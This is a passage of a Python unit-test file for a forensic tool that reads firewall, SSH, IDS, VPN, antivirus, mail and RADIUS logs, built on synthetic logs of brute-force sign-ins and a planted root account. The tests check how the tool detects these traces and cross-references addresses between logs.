"""Logs of other machines (firewalls, storage boxes, cloud services and any other program), files somebody asked to have
read or opened, and internet addresses held against each other. Everything here is made up."""
from __future__ import annotations

import bz2
import gzip
import io
import json
import lzma
import os
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tests"))
from archives import sevenz  # noqa: E402

FAR, NEAR = "203.0.113.50", "10.0.0.20"


def firewall(n: int = 40, far: str = FAR, port: int = 3389) -> bytes:
    """Lines a Linux firewall writes: one address let in to a machine inside, and others refused."""
    rows = []
    for i in range(n):
        rows.append(f"Mar 11 0{i % 6}:{i % 60:02d}:07 gate kernel: [UFW ALLOW] IN=eth0 OUT=eth1 MAC=00:11 SRC={far} DST={NEAR} LEN=60 TTL=50 ID={i} PROTO=TCP SPT={40000 + i} DPT={port} WINDOW=64240 SYN URGP=0")
        rows.append(f"Mar 11 0{i % 6}:{i % 60:02d}:09 gate kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:11 SRC=198.51.100.{i % 200 + 1} DST={NEAR} LEN=60 TTL=50 ID={i} PROTO=TCP SPT={50000 + i} DPT=23 WINDOW=64240 SYN URGP=0")
    return ("\n".join(rows) + "\n").encode()


def odd_log(n: int = 60) -> bytes:
    """A log of a program nobody has heard of."""
    return "".join(f"2026-03-11 0{i // 60}:{i % 60:02d}:11 INFO worker-{i % 3} job {i} finished for {FAR}\r\n" for i in range(n)).encode()


def sshd(user: str = "backup", ip: str = FAR) -> bytes:
    return "".join([f"Mar 11 01:0{i}:12 web1 sshd[{900 + i}]: Failed password for {user} from {ip} port {5000 + i} ssh2\n" for i in range(8)]
                   + [f"Mar 11 01:09:12 web1 sshd[950]: Accepted password for {user} from {ip} port 5100 ssh2\n"]).encode()


def zipped(files: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files.items():
            z.writestr(name, data)
    return out.getvalue()


def tarred(files: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as t:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size, info.mtime = len(data), 1773200000
            t.addfile(info, io.BytesIO(data))
    return out.getvalue()


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class Case(unittest.TestCase):
    maxDiff = None

    def open(self, files: dict[str, bytes] | list[tuple[str, bytes]], asks: list = (), choices: dict | None = None, story: str = "", fails: bool = False):
        with tempfile.TemporaryDirectory() as folder:
            named = []
            for i, (name, data) in enumerate(files.items() if isinstance(files, dict) else files):
                (Path(folder) / str(i)).write_bytes(data)
                named.append([str(Path(folder) / str(i)), name])
            plan = Path(folder) / "plan.json"
            plan.write_text(json.dumps({"files": named, "asks": list(asks), "choices": choices, "story": story}), encoding="utf-8")
            done = subprocess.run(["node", str(ROOT / "tests" / "worker_other.js"), str(ROOT), str(plan)], capture_output=True, text=True, encoding="utf-8", env=dict(os.environ))
        if done.returncode == 3:
            self.skipTest("Node is older than 20")
        if fails:
            self.assertEqual(done.returncode, 1, done.stdout[:300])
            return done.stderr
        self.assertEqual(done.returncode, 0, done.stderr[-2000:])
        got = json.loads(done.stdout)
        return got["summary"], got["answers"]

    def kinds(self, evidence: dict) -> dict:
        return {k: v["read"] for k, v in evidence["kinds"].items() if v["read"]}


class NobodysFiles(Case):
    """Files among the system's own whose owner no account has: what is left when root unpacks somebody else's tools there."""
    PASSWD = "root:x:0:0:root:/root:/bin/bash\nbin:x:1:1:bin:/bin:/sbin/nologin\nsam:x:1000:1000::/home/sam:/bin/bash\n"

    def rows(self, passwd: str = PASSWD, owner: int = 1010, where: str = "/usr/share/example", mode: str = "-rwxr-xr-x"):
        row = "0|{}|{}|{}|{}|100|5000|1773190000|1773190000|1773190000|0\n"
        body = "".join(row.format(name, 100 + i, *more) for i, (name, more) in enumerate([
            ("/usr/bin/ls", ("-rwxr-xr-x", 0)), ("/usr/bin/crontab", ("-rwxr-sr-x", 0)), ("/etc/passwd", ("-rw-r--r--", 0)), ("/home/sam/run.sh", ("-rwxr-xr-x", 1000)),
            (where + "/one", (mode, owner)), (where + "/two", (mode, owner)), (where + "/read.me", ("-rw-r--r--", owner))]))
        _, (found,) = self.open({"case.zip": zipped({"bodyfile/bodyfile.txt": body.encode(), "[root]/etc/passwd": passwd.encode(), "[root]/var/log/auth.log": sshd()})}, [["findings"]])
        return [f["event"]["detail"] for f in found["findings"] if f["rule"] == "ev-nix-stranger"]

    def test_an_owner_nobody_has(self):
        said = self.rows()
        self.assertEqual(len(said), 1)
        self.assertIn("3 files belong to account number 1010", said[0])
        self.assertIn("2 of them can be run", said[0])

    def test_ordinary_owners(self):
        self.assertEqual(self.rows(owner=1000), [])  # an account of this machine
        self.assertEqual(self.rows(where="/usr/local/example"), [])  # what somebody put there for themselves
        self.assertEqual(self.rows(where="/opt/example"), [])
        self.assertEqual(self.rows(mode="-rw-r--r--"), [])  # nothing that runs
        self.assertEqual(self.rows(owner=1200500), [])  # an account of a domain
        self.assertEqual(self.rows(passwd=self.PASSWD + "+::::::\n"), [])  # accounts from somewhere else


class LogsByThemselves(Case):
    def test_a_firewall_log_by_itself_is_a_case(self):
        summary, (evidence, found) = self.open({"gate.txt": firewall()}, [["evidence"], ["findings"]])
        self.assertTrue(summary["evidence"])
        self.assertEqual(self.kinds(evidence), {"firewall": 1})
        self.assertIn("logs by themselves", " ".join(summary["warnings"]))
        mine = [f for f in found["findings"] if f["rule"] == "ev-fw-in"]
        self.assertEqual(len(mine), 1, [f["rule"] for f in found["findings"]])
        self.assertEqual(mine[0]["event"]["host"], FAR)

    def test_a_sign_in_that_came_back_is_dated_from_the_first(self):
        """The first sign-in, after the wrong tries, is what matters: not only the one two days later."""
        line = 'date=2026-03-{} time={} devname="FG-EXAMPLE" devid="FG100EXAMPLE" tz="+0000" logid="0101039426" type="event" subtype="vpn" action="{}" user="sam" remip=' + FAR
        rows = [line.format(10, f"01:{i:02d}:07", "ssl-login-fail") for i in range(12)] + [line.format(10, "01:13:07", "tunnel-up"), line.format(12, "02:00:07", "tunnel-up")]
        _, (found, report) = self.open({"gate.log": ("\n".join(rows) + "\n").encode()}, [["findings"], ["report", {"name": "x"}]])
        [mine] = [f for f in found["findings"] if f["rule"] == "ev-fw-vpn-guessed"]
        self.assertEqual((mine["first"], mine["when"], mine["event"]["n"], mine["event"]["times"]), ("2026-03-10 01:13:07", "2026-03-12 02:00:07", 1, 2))
        self.assertIn("It first happened 2026-03-10 01:13:07.", report)
        # What a firewall refused most is nothing anybody typed.
        self.assertIn("<h2>What stands out in other logs and settings</h2>", report)
        self.assertNotIn("Typed commands worth reading", report)

    def test_what_settings_show_has_no_day_of_its_own(self):
        settings = b"#config-version=FGT60F-7.0.12-FW-build0523-230606:opmode=0:vdom=0:user=admin\nconfig firewall policy\n    edit 9\n        set srcintf \"wan1\"\n        set dstintf \"internal\"\n        set action accept\n        set srcaddr \"all\"\n        set dstaddr \"all\"\n        set service \"ALL\"\n    next\nend\n"
        _, (found, report) = self.open({"gate.conf": settings, "gate.log": firewall()}, [["findings"], ["report", {"name": "x"}]])
        saved = {f["rule"]: bool(f["event"].get("saved")) for f in found["findings"]}
        self.assertTrue(saved["ev-device-firmware"])
        self.assertFalse(saved["ev-fw-in"])
        happened = report.split("<h2>In the order it happened</h2>")[1].split("<h2>")[0]
        self.assertIn("The firewall let the internet in", happened)
        self.assertNotIn("software version", happened)
        self.assertIn("<b>Settings saved 2026-03-11", report)

    def test_a_sensors_log_by_itself_is_a_case(self):
        line = "03/11/2026-01:%02d:07.000001  [**] [1:%d:3] %s [**] [Classification: %s] [Priority: %d] {TCP} %s:%d -> %s:%d\n"
        log = "".join(line % (i, 2100366, "ICMP PING Example", "Misc activity", 3, "198.51.100.7", 4000 + i, NEAR, 80) for i in range(12))
        log += line % (30, 2100498, "GPL ATTACK_RESPONSE id check returned root", "Potentially Bad Traffic", 2, NEAR, 80, FAR, 40123)
        for name in ("fast.log", "guard.txt"):
            with self.subTest(name):
                _, (evidence, found, kit, table) = self.open({name: log.encode()}, [["evidence"], ["findings"], ["toolkit"], ["tool", {"tool": "sensor"}]])
                self.assertEqual(self.kinds(evidence), {"sensor": 1})
                high = [f for f in found["findings"] if f["rule"] == "ev-sensor-broke-in"]
                self.assertEqual([f["event"]["host"] for f in high], [FAR])
                self.assertEqual({t["id"]: t["n"] for t in kit["tools"]}["sensor"], table["total"])
                self.assertGreater(table["total"], 1)

    def test_one_alert_for_many_addresses_is_one_finding(self):
        line = "03/11/2026-0%d:%02d:07.000001  [**] [1:%d:3] %s [**] [Classification: Web Application Attack] [Priority: 1] {TCP} %s:4000 -> %s:80\n"
        log = "".join(line % (h, i, sid, name, ip, NEAR) for h, (sid, name) in enumerate([(990001, "EXAMPLE odd page"), (990002, "EXAMPLE other page")], 1) for i, ip in enumerate(["198.51.100.7", "198.51.100.8", FAR]))
        _, (found,) = self.open({"fast.log": log.encode()}, [["findings"]])
        mine = [f["event"]["detail"] for f in found["findings"] if f["rule"] == "ev-sensor-alert"]
        self.assertEqual(len(mine), 2, mine)
        self.assertTrue(all("for 2 more addresses" in d for d in mine), mine)

    def test_one_address_that_sets_off_many_rules_is_one_finding(self):
        line = "03/11/2026-01:0%d:07.000001  [**] [1:%d:3] %s [**] [Classification: Web Application Attack] [Priority: 1] {TCP} %s:4000 -> %s:80\n"
        log = "".join(line % (i, 990001 + i, f"EXAMPLE odd page {i}", FAR, NEAR) for i in range(6)) + line % (7, 990001, "EXAMPLE odd page 0", "198.51.100.7", NEAR)
        _, (found,) = self.open({"fast.log": log.encode()}, [["findings"]])
        mine = {f["event"]["host"]: f["event"]["detail"] for f in found["findings"] if f["rule"] == "ev-sensor-alert"}
        self.assertEqual({FAR, "198.51.100.7"}, set(mine))
        self.assertIn("set off 5 more rules on that day: EXAMPLE odd page", mine[FAR])
        self.assertNotIn("more rules", mine["198.51.100.7"])

    def test_a_firewall_that_does_not_say_what_it_did(self):
        """Many Linux firewalls write a line and not what became of it."""
        line = "Mar 11 02:%02d:07 gate kernel: %s IN=eth1 OUT=eth0 SRC=" + NEAR + " DST=" + FAR + " LEN=60 TTL=63 ID=%d DF PROTO=TCP SPT=4%03d DPT=%d WINDOW=5840 RES=0x00 SYN URGP=0\n"
        def out(word, port):
            _, (found,) = self.open({"kern.txt": "".join(line % (i, word, i, i, port) for i in range(20)).encode()}, [["findings"]])
            return [(f["event"]["what"], f["event"]["detail"].split(". This is")[0]) for f in found["findings"] if f["rule"] == "ev-fw-out"]
        (what, detail), = out("SEEN:", 6667)
        self.assertTrue(what.startswith("An inside machine tried to reach the internet on IRC"), what)
        self.assertIn("does not say whether it was let through", detail)
        self.assertIn("was let out to", out("[UFW ALLOW]", 6667)[0][1])
        self.assertEqual(out("SEEN:", 443), [])
        self.assertEqual(out("[UFW BLOCK]", 6667), [])

    def test_a_proxys_log_is_known_by_its_folder(self):
        """Apache's log has the same name."""
        squid = "".join(f"17732{i:05d}.123    45 {NEAR} TCP_MISS/200 1500 GET http://shop.example/a{i} - HIER_DIRECT/{FAR} text/html\n" for i in range(30)).encode()
        web = "".join(f'{FAR} - - [11/Mar/2026:01:{i:02d}:07 +0000] "GET /a{i}.html HTTP/1.1" 200 512 "-" "Example/1.0"\n' for i in range(30)).encode()
        _, (evidence,) = self.open({"case.zip": zipped({"var/log/squid/access.log": squid, "var/log/apache2/access.log": web, "var/log/auth.log": sshd()})}, [["evidence"]])
        self.assertEqual(self.kinds(evidence), {"sensor": 1, "weblog": 1, "linux": 1})

    def test_a_log_saved_in_another_way_reads_the_same(self):
        """PowerShell writes two bytes for each letter, and Windows ends a line with two characters."""
        table = '_time,_raw\r\n' + "".join(f'x,"{line}"\r\n' for line in firewall().decode().splitlines())
        audit = "".join(f'type=SYSCALL msg=audit(17731900{i}.123:{i}): arch=c000003e syscall=59 success=yes exit=0 pid=9{i} auid=1000 uid=0 comm="ls" exe="/usr/bin/ls" key=(null)\n' for i in range(10, 40))
        for name, data in {"gate.txt": firewall(), "jobs.log": odd_log(), "signs.txt": sshd(), "splunk.csv": table.encode(), "audit.txt": audit.encode()}.items():
            text, said = data.decode(), []
            for way in (data, text.replace("\r\n", "\n").replace("\n", "\r\n").encode(), text.encode("utf-8-sig"), text.encode("utf-16"), gzip.compress(text.encode("utf-16"))):
                _, (evidence, found, look) = self.open({name + (".gz" if way[:2] == b"\x1f\x8b" else ""): way}, [["evidence"], ["findings"], ["look", {"path": name + (".gz" if way[:2] == b"\x1f\x8b" else "")}]])
                said.append([[(f["kind"], f["what"], f["records"], f["from"], f["to"]) for f in evidence["more"]["files"]], sorted((f["rule"], f["event"]["what"], f["event"]["detail"]) for f in found["findings"]), look["total"]])
            with self.subTest(name):
                self.assertGreater(said[0][2], 0)
                self.assertEqual([x for x in said if x != said[0]], [])

    def test_what_virus_protection_found(self):
        """An export of the console has every machine: one finding for each threat, and which machines it was on."""
        def threat(machine, name, action, n):
            return json.dumps({"event_type": "Threat_Event", "ipv4": f"10.0.0.{n}", "hostname": machine, "occured": f"11-Mar-2026 09:0{n}:00", "threat_type": "Trojan", "threat_name": name,
                               "object_uri": "file:///C:/Users/sam/AppData/Local/Temp/one.exe", "action_taken": action, "username": "CORPX\\sam"})
        text = "\n".join([threat("desk-1.example.com", "Win32/Example.Backdoor", "Deleted", 1), threat("desk-2.example.com", "Win32/Example.Backdoor", "Deleted", 2),
                          threat("desk-3.example.com", "Win32/Sample.B", "Retained", 3), threat("desk-4.example.com", "Eicar test file", "Deleted", 4)]) + "\n"
        _, (evidence, found, ai) = self.open({"export.json": text.encode()}, [["evidence"], ["findings"], ["aiExport", {"name": "x", "hide": True}]])
        self.assertEqual([(f["kind"], f["records"]) for f in evidence["more"]["files"]], [("antivirus", 4)])
        self.assertIn("Example.Backdoor", ai["text"])
        for name in ("desk-1", "desk-3", "desk-4", "sam"):
            self.assertNotRegex(ai["text"], rf"(?i)\b{name}\b")
        by = {f["rule"]: f for f in found["findings"]}
        self.assertEqual(sorted(by), ["ev-av-left", "ev-av-serious", "ev-av-unwanted"])
        self.assertIn("On 2 machines: desk-1.example.com, desk-2.example.com", by["ev-av-serious"]["event"]["detail"])
        self.assertIn("desk-3", by["ev-av-left"]["event"]["detail"])

    def test_mail_that_was_delivered_comes_before_mail_that_was_stopped(self):
        def mail(n, virus, did):
            return (f'<187>date=2026-03-11,time=09:0{n}:00,device_id=FEVM020000000001,log_id=0200025843,type=statistics,pri=information,session_id="s{n}-s{n}",client_ip="198.51.100.7",'
                    f'from="bad@example.net",to="pat{n}@example.com",subject="Invoice",virus="{virus}",disposition="{did}",classifier="{"Virus Signature" if virus else "Not Spam"}"\n')
        text = mail(1, "Example-Test-Virus", "Accept") + mail(2, "Example-Test-Virus", "System Quarantine") + mail(3, "", "Accept") + mail(4, "Example-Other", "System Quarantine")
        _, (evidence, found, ai) = self.open({"mail.txt": text.encode()}, [["evidence"], ["findings"], ["aiExport", {"name": "x", "hide": True}]])
        self.assertEqual([(f["kind"], f["records"]) for f in evidence["more"]["files"]], [("sensor", 4)])
        by = {f["rule"]: f for f in found["findings"]}
        self.assertEqual(sorted(by), ["ev-sensor-mail", "ev-sensor-mail-stopped"])
        self.assertIn("pat1@example.com", by["ev-sensor-mail"]["event"]["detail"])
        self.assertFalse(by["ev-sensor-mail"].get("calm"))
        self.assertIn("stopped every one", by["ev-sensor-mail-stopped"]["calm"])
        self.assertNotIn("pat1", ai["text"])

    def test_who_a_radius_server_let_in(self):
        """Ordinary sign-ins from the internet are one weak finding, and one after many refusals is a strong one of its own."""
        def line(minute, said, who, ip):
            return f"Wed Mar 11 09:{minute:02d}:00 2026 : Auth: ({minute}) {said}: [{who}] (from client vpn port 0 cli {ip})\n"
        text = "".join([line(1, "Login OK", "ann", "198.51.100.7"), line(2, "Login OK", "ben", "198.51.100.8")]
                       + [line(10 + i, "Login incorrect (pap: wrong)", "cat", FAR) for i in range(8)] + [line(20, "Login OK", "cat", FAR)])
        _, (evidence, found) = self.open({"radius.log": text.encode()}, [["evidence"], ["findings"]])
        self.assertEqual([(f["kind"], f["records"]) for f in evidence["more"]["files"]], [("sensor", 11)])
        by = {}
        for f in found["findings"]:
            by.setdefault(f["rule"], []).append(f)
        self.assertEqual({k: len(v) for k, v in by.items()}, {"ev-sensor-signin-guessed": 1, "ev-sensor-vpn": 1})
        self.assertIn("cat", by["ev-sensor-signin-guessed"][0]["event"]["detail"])

    def test_a_log_nobody_knows_is_a_table(self):
        summary, (evidence, kit, table) = self.open({"jobs.log": odd_log()}, [["evidence"], ["toolkit"], ["look", {"path": "jobs.log"}]])
        self.assertEqual(self.kinds(evidence), {"anylog": 1})
        self.assertEqual({t["id"]: t["n"] for t in kit["tools"]}["anylog"], 1)
        self.assertEqual(table["total"], 60)
        self.assertGreater(len(table["columns"]), 2)

    def test_a_packed_log_is_read(self):
        for name, data in {"jobs.log.gz": gzip.compress(odd_log()), "jobs.log.bz2": bz2.compress(odd_log()), "jobs.log.xz": lzma.compress(odd_log())}.items():
            with self.subTest(name):
                _, (evidence, table) = self.open({name: data}, [["evidence"], ["look", {"path": name}]])
                self.assertEqual(self.kinds(evidence), {"anylog": 1})
                self.assertEqual(table["total"], 60)

    def test_a_list_of_files_is_still_a_list(self):
        listing = "FullName,Length,LastWriteTime\r\n" + "".join(f"C:\\Shares\\Staff\\letter {i}.docx,{1000 + i},2026-03-11 01:0{i}:00\r\n" for i in range(9))
        summary, (evidence,) = self.open({"list.csv": listing.encode()}, [["evidence"]])
        self.assertEqual((summary["files"], evidence["ready"]), (9, False))
        # And beside a log it is not taken for one.
        summary, (evidence,) = self.open({"list.csv": listing.encode(), "gate.txt": firewall()}, [["evidence"]])
        self.assertEqual(self.kinds(evidence).get("anylog"), None)

    def test_ordinary_text_is_no_log(self):
        said = self.open({"notes.txt": b"Dear all,\r\nthe meeting on Tuesday is at three.\r\nBring the plans.\r\n", "other.txt": b"Milk\r\nEggs\r\nBread\r\n"}, fails=True)
        self.assertIn("nothing among them that Trawl reads", said)

    def test_a_log_opens_whatever_it_looks_like(self):
        """One log dropped by itself is there to be read, so it is shown as a table when nobody knows it."""
        odd = {"one record.json": b'{"name": "scan", "result": {"host": "web1", "state": "done"}}', "app-trace.log": b"worker started\nworker stopped\nworker started\n",
               "crash.log": b"worker started\n" + b"\0" * 60 + b"\nworker stopped with an error, see the other log for what came before\n" * 6,
               "ssl.log": b'[10/Mar/2026:09:45:56 +0000] 203.0.113.9 TLSv1.2 EXAMPLE-CIPHER "GET /a HTTP/1.1" 1375\n' * 4,
               "odd.@20260310.s": b"Tue Mar 10 00:06:30 2026 Info: Example 15232 finished\n" * 4,
               "paths.log": b'type=thing msg=x: cwd="/home/sam" exe="/usr/bin/example"\n' * 5}
        for name, data in odd.items():
            with self.subTest(name):
                _, (evidence, table) = self.open({name: data}, [["evidence"], ["look", {"path": name}]])
                self.assertEqual(self.kinds(evidence), {"anylog": 1})
                self.assertGreater(table["total"], 0)

    def test_every_record_and_its_time_is_read(self):
        first, last = "2026-03-11 01:00:00", "2026-03-11 01:01:00"
        logs = {"a list in each record.json": "".join(json.dumps({"rows": [{"a": 1}, {"a": 2}], "createdAt": f"2026-03-11T01:0{i}:00Z"}) + "\n" for i in range(2)),
                "one record with a list.json": json.dumps({"eventTime": "2026-03-11T01:00:00Z", "rows": [{"a": 1}, {"a": 2}]}),
                "colons in the date.log": "".join(f"2026:03:11-01:0{i}:00 gate named[7]: example\n" for i in range(2)),
                "short month.log": "".join(f"2026-3-11 01:0{i}:00 example\n" for i in range(2))}
        for name, text in logs.items():
            with self.subTest(name):
                _, (evidence,) = self.open({name: text.encode()}, [["evidence"]])
                got, one = evidence["more"]["files"][0], name.startswith("one")
                self.assertEqual((got["kind"], got["records"], got["from"], got["to"]), ("anylog", 1 if one else 2, first, first if one else last))

    def test_a_name_that_is_wrong_about_what_is_in_it(self):
        """An empty page would read as "nothing happened"."""
        squid = "".join(f"17732{i:05d}.123    45 {NEAR} TCP_MISS/200 1500 GET http://shop.example/a{i} - HIER_DIRECT/{FAR} text/html\n" for i in range(30)).encode()
        for name, data, kind in (("access.log", squid, "sensor"), ("access.log", firewall(), "firewall"), ("error.log", odd_log(), "anylog"), ("u_ex260311.log", sshd(), "linux")):
            with self.subTest(kind):
                _, (evidence,) = self.open({name: data}, [["evidence"]])
                self.assertEqual(self.kinds(evidence), {kind: 1})
                self.assertEqual(sum(k["files"] for k in evidence["kinds"].values()), 1)
        # Beside others too, and then what nobody knows is listed as not read.
        _, (evidence,) = self.open({"case.zip": zipped({"a/access.log": firewall(), "a/b/error.log": b"nothing\nof the\nkind\n", "var/log/auth.log": sshd()})}, [["evidence"]])
        self.assertEqual(self.kinds(evidence), {"firewall": 1, "linux": 1})
        self.assertEqual(evidence["unread"], 1)

    def test_an_audit_log_of_any_name(self):
        row = 'type=SYSCALL msg=audit(17731900{0:02d}.123:{0}): arch=c000003e syscall=59 success=yes exit=0 pid=9{0} auid=1000 uid=0 comm="ls" exe="/usr/bin/ls" key=(null)\n'
        _, (evidence,) = self.open({"from the server.txt": "".join(row.format(i) for i in range(10, 40)).encode()}, [["evidence"]])
        self.assertEqual(self.kinds(evidence), {"linux": 1})

    def test_a_list_of_paths_is_still_a_list(self):
        for rows in (["C:\\Shares\\Staff\\letter 1.docx", "C:\\Shares\\a=b.txt"], ["/srv/share/one.txt", "/srv/share/12:30 notes.txt"], ["Staff files\\letters\\one.docx", "Staff files\\two.docx"], ["./one/two.txt", "./three.txt"]):
            with self.subTest(rows[0]):
                summary, (evidence,) = self.open({"list.txt": "\r\n".join(rows).encode()}, [["evidence"]])
                self.assertEqual((summary["files"], evidence["ready"]), (2, False))
        tree = {"name": "Shares", "children": [{"name": "one.txt", "size": 10}, {"name": "two.txt", "size": 20}]}
        summary, (evidence,) = self.open({"list.json": json.dumps(tree).encode()}, [["evidence"]])
        self.assertEqual((summary["files"], evidence["ready"]), (2, False))

    def test_the_devices_own_lines_in_an_export_of_a_log_system(self):
        """Splunk, Elastic, Graylog and Docker hand a line out in a field of a record of their own."""
        lines = firewall().decode().splitlines()
        table = "_time,host,_raw\r\n" + "".join(f'2026-03-11T00:00:0{i % 10}Z,gate,"{line}"\r\n' for i, line in enumerate(lines))
        exports = {
            "splunk.csv": table.encode(),
            "splunk.json": "".join(json.dumps({"preview": False, "result": {"_time": "x", "_raw": line}}) + "\n" for line in lines).encode(),
            "elastic.ndjson": "".join(json.dumps({"_index": "logs", "_source": {"@timestamp": "2026-03-11T00:00:00Z", "event": {"original": line}}}) + "\n" for line in lines).encode(),
            "list.json": json.dumps([{"timestamp": "2026-03-11T00:00:00Z", "message": line} for line in lines], indent=1).encode(),
            "inside.json": json.dumps({"events": [{"message": line} for line in lines]}, indent=1).encode(),
            "container-json.log": "".join(json.dumps({"log": line + "\n", "stream": "stdout", "time": "2026-03-11T00:00:00Z"}) + "\n" for line in lines).encode(),
        }
        _, (plain,) = self.open({"gate.txt": firewall()}, [["findings"]])
        want = sorted((f["rule"], f["event"]["host"]) for f in plain["findings"])
        self.assertTrue(want)
        for name, data in exports.items():
            with self.subTest(name):
                _, (evidence, found, look) = self.open({name: data}, [["evidence"], ["findings"], ["look", {"path": name}]])
                self.assertEqual(self.kinds(evidence), {"firewall": 1})
                self.assertEqual(sorted((f["rule"], f["event"]["host"]) for f in found["findings"]), want)
                self.assertIn("export from a log system", " ".join(evidence["more"]["files"][0]["notes"]))
                self.assertEqual(look["total"], len(lines))

    def test_an_archive_of_logs_alone(self):
        for name, data in {"logs.zip": zipped({"a/jobs.log": odd_log(), "a/gate.txt": firewall()}), "logs.tar.xz": lzma.compress(tarred({"a/jobs.log": odd_log(), "a/gate.txt": firewall()})),
                           "logs.tar.bz2": bz2.compress(tarred({"a/jobs.log": odd_log(), "a/gate.txt": firewall()})), "logs.7z": sevenz([("lzma2", {"a/jobs.log": odd_log(), "a/gate.txt": firewall()})])}.items():
            with self.subTest(name):
                _, (evidence,) = self.open({name: data}, [["evidence"]])
                self.assertEqual(evidence["kinds"]["firewall"]["read"], 1)


class BesideACollection(Case):
    def test_a_log_dropped_beside_a_collection(self):
        _, (evidence, found, kit) = self.open({"gate.txt": firewall(), "jobs.log": odd_log()}, [["evidence"], ["findings"], ["toolkit"]], story="paste")
        self.assertEqual((evidence["kinds"]["firewall"]["read"], evidence["kinds"]["anylog"]["read"]), (1, 1))
        self.assertTrue(any(f["rule"] == "ev-fw-in" for f in found["findings"]))
        self.assertGreater({t["id"]: t["n"] for t in kit["tools"]}["prefetch"], 0)
        # What a log has most of is no list of what somebody typed.
        _, (alone,) = self.open({}, [["toolkit"]], story="paste")
        before, after = ({t["id"]: t["n"] for t in k["tools"]} for k in (alone, kit))
        self.assertEqual((after["lists"], before.get("summaries", 0)), (before["lists"], 0))
        self.assertGreater(after["summaries"], 0)

    def test_other_findings_stay_as_they_were(self):
        _, (before,) = self.open({}, [["findings"]], story="paste")
        _, (after,) = self.open({"gate.txt": firewall(), "jobs.log": odd_log()}, [["findings"]], story="paste")
        old, new = {f["key"]: f["rule"] for f in before["findings"]}, {f["key"]: f["rule"] for f in after["findings"]}
        self.assertEqual({k: v for k, v in new.items() if k in old}, old)
        self.assertTrue(all(r.startswith(("ev-fw-", "ev-any-")) for k, r in new.items() if k not in old))

    def test_the_list_of_files_stays_when_more_is_added(self):
        """A list of the whole drive, dropped by itself, is still the list when a zip of tables and logs comes beside it."""
        alone, _ = self.open({}, story="vpn")
        table = b"Name,Colour\r\none,red\r\ntwo,blue\r\n"
        for more in ({"jobs.csv": odd_log(), "colours.csv": table}, {"notes.txt": odd_log()}, {"gate.log": firewall(), "colours.csv": table, "paths.txt": b"C:\\a\\b.txt\r\nC:\\a\\c.txt\r\n"}):
            with self.subTest(list(more)):
                summary, (unread,) = self.open({"more.zip": zipped(more)}, [["tool", {"tool": "unread"}]], story="vpn")
                self.assertEqual((summary["files"], summary["format"], summary["warnings"]), (alone["files"], alone["format"], alone["warnings"]))
                self.assertFalse([r["name"] for r in unread["rows"] if "break-in" in r["name"]], "the list was read")

    def test_two_lists_of_files_are_not_guessed_between(self):
        paths = lambda name: (f"Path,Size\r\nC:\\Data\\{name}.txt,10\r\nC:\\Data\\other.txt,20\r\n").encode()
        summary, _ = self.open({"one.csv": paths("one"), "two.csv": paths("two"), "gate.log": firewall()})
        self.assertIn("More than one list of files was given (one.csv, two.csv)", " ".join(summary["warnings"]))
        self.assertNotIn("There is no $MFT", " ".join(summary["warnings"]))
        summary, _ = self.open({"one.csv": paths("one"), "gate.log": firewall()})
        self.assertEqual((summary["files"], summary["warnings"]), (2, []))

    def test_an_address_is_held_against_the_other_logs(self):
        _, (found, addresses, report, csv) = self.open({"var/log/auth.log": sshd(), "gate.txt": firewall()}, [["findings"], ["tool", {"tool": "addresses", "q": FAR}], ["report", {"name": "x"}], ["csv", {"kind": "findings", "filters": {}}]])
        mine = [f for f in found["findings"] if f["rule"].startswith("ev-ssh")]
        self.assertTrue(mine, [f["rule"] for f in found["findings"]])
        crossed = [x for f in mine for x in f.get("crossed", [])]
        self.assertEqual({(x["ip"], x["by"]) for x in crossed}, {(FAR, "Firewall logs")})
        self.assertIn("let through 40 times", crossed[0]["said"])
        # And the firewall's finding has the sign-ins.
        gate = [x for f in found["findings"] if f["rule"] == "ev-fw-in" for x in f["crossed"]]
        self.assertEqual([(x["ip"], x["by"], x["from"], x["said"]) for x in gate], [(FAR, "Linux and ESXi logs", "auth.log", "1 sign-in that worked as backup and 8 tries that failed")])
        self.assertEqual({k for k, v in found["evidence"].items() if v}, {"linux", "firewall"})
        self.assertEqual(addresses["total"], 1)
        self.assertEqual(addresses["rows"][0]["cells"][1], 2)
        self.assertIn(f"{FAR} is also in: Firewall logs", report)
        self.assertIn(f"{FAR} is also in: Firewall logs", csv)

    def test_the_ai_export_hides_an_address_it_met_in_another_log(self):
        _, (text,) = self.open({"var/log/auth.log": sshd(), "gate.txt": firewall()}, [["aiExport", {"name": "x", "hide": True}]])
        self.assertNotIn(FAR, json.dumps(text["text"] if "text" in text else text))


def server(*machines: str, ip: str = FAR) -> bytes:
    """What a log server keeps of several machines, all in one file. The same address tries each and gets in to the last."""
    rows = []
    for i in range(20):
        for m in machines:
            rows.append(f"Mar 11 01:{i:02d}:12 {m} sshd[{900 + i}]: Failed password for root from {ip} port {5000 + i} ssh2")
            rows.append(f"Mar 11 01:{i:02d}:13 {m} CRON[{700 + i}]: (root) CMD (test -x /usr/sbin/anacron)")
    rows.append(f"Mar 11 01:30:12 {machines[-1]} sshd[950]: Accepted password for root from {ip} port 5100 ssh2")
    rows.append(f"Mar 11 01:31:12 {machines[-1]} useradd[990]: new user: name=helper, UID=0, GID=0, home=/home/helper, shell=/bin/bash")
    return ("\n".join(rows) + "\n").encode()


class LogServers(Case):
    def found(self, files: dict[str, bytes], *more, **how):
        summary, (evidence, found, *rest) = self.open(files, [["evidence"], ["findings"], *more], **how)
        return evidence, {f["rule"]: f for f in found["findings"]}, rest

    def test_a_file_with_the_lines_of_many_machines(self):
        evidence, by, _ = self.found({"case.zip": zipped({"logs/all.log": server("web1", "db2"), "logs/other.md": b"x"})})
        self.assertEqual(self.kinds(evidence), {"linux": 1})
        guessed = by["ev-ssh-guessed"]["event"]
        self.assertTrue(guessed["detail"].startswith("On db2. From 203.0.113.50"), guessed["detail"])
        self.assertIn("after 20 failed tries", guessed["detail"])
        self.assertIn("On db2", by["ev-account"]["event"]["detail"])

    def test_tries_at_one_machine_do_not_count_for_another(self):
